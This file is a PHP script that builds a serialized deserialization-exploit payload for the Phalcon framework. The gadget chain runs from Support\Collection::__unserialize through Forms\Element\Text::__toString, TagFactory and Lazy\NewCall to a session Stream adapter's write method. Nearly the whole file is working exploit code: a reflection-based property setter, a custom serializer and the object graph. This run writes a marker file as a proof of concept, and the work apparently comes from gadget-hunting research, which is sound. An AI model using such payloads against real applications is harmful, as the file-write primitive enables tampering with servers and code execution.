<?php
/**
 * PHP deserialization-chain payload generator
 * project: phalcon  chain: fw-newcall-session-write
 * chain: Support\Collection::__unserialize (data["type"] assigned to ?string property => coercive __toString) → Collection::__unserialize type-coercion -> Forms\Element\Text::__toString -> render -> TagFactory::newInstance -> call_user_func → Lazy\NewCall::resolve -> Container::new("svc") -> Session\Adapter\
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-newcall-session-write.php > payload.ser
 */

namespace Phalcon\Support {

}

namespace Phalcon\Forms\Element {

}

namespace Phalcon\Html {

}

namespace Phalcon\Html\Helper\Input\Select {

}

namespace Phalcon\Mvc\Model\Resultset {

}

namespace Phalcon\Container {

}

namespace Phalcon\Container\Definition {

}

namespace Phalcon\Container\Resolver\Lazy {

}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v16 = new SOBJ('Phalcon\\Container\\Definition\\ServiceDefinition', ["\x00*\x00serviceName" => "svc", "\x00*\x00type" => "string", "\x00*\x00raw" => "Phalcon\\Session\\Adapter\\Stream", "\x00*\x00className" => "Phalcon\\Session\\Adapter\\Stream", "\x00*\x00arguments" => [0 => ["savePath" => "/data/phpggc-hunt/projects/phalcon/exh/proof/fw-newcall-session-write.fw.dir/", "prefix" => ""]], "\x00*\x00constructorArgs" => [], "\x00*\x00frozen" => false, "\x00*\x00extenders" => [], "\x00*\x00tags" => [], "\x00*\x00container" => null, "\x00*\x00factory" => null, "\x00*\x00isCacheable" => false, "\x00*\x00lifetime" => "scoped"]);
$v14 = new SOBJ('Phalcon\\Container\\Container', ["\x00*\x00services" => ["svc" => $v16], "\x00*\x00autowire" => false, "\x00*\x00instances" => [], "\x00*\x00parameters" => [], "\x00*\x00aliases" => [], "\x00*\x00tags" => [], "value" => "row"]);
$v12 = new SOBJ('Phalcon\\Mvc\\Model\\Resultset\\Complex', ["rows" => [0 => $v14], "cache" => null, "columnTypes" => [], "hydrateMode" => 0]);
$v47 = new SOBJ('Phalcon\\Container\\Resolver\\Lazy\\NewCall', ["\x00*\x00id" => "svc", "\x00*\x00method" => "write", "\x00*\x00arguments" => [0 => "out.txt", 1 => "HUNT_fw_fw-newcall-session-write"]]);
$v11 = new SOBJ('Phalcon\\Html\\Helper\\Input\\Select\\ResultsetData', ["\x00*\x00resultset" => $v12, "\x00*\x00using" => [0 => "value", 1 => "value"], "\x00*\x00attributesMap" => ["x" => [0 => $v47, 1 => "resolve"]], "\x00*\x00resolvedAttributes" => null, "\x00*\x00resolvedOptions" => null]);
$v8 = new SOBJ('Phalcon\\Html\\TagFactory', ["\x00*\x00factories" => ["inputText" => [0 => $v11, 1 => "getAttributes"]], "\x00*\x00instances" => []]);
$v3 = new SOBJ('Phalcon\\Forms\\Element\\Text', ["\x00*\x00name" => "probe", "\x00*\x00method" => "inputText", "\x00*\x00value" => null, "\x00*\x00form" => null, "\x00*\x00tagFactory" => $v8, "\x00*\x00attributes" => [], "\x00*\x00filters" => [], "\x00*\x00options" => [], "\x00*\x00validators" => []]);
$v1 = new SOBJ('Phalcon\\Support\\Collection', ["data" => [], "type" => $v3]);

echo hunt_ws($v1);
}
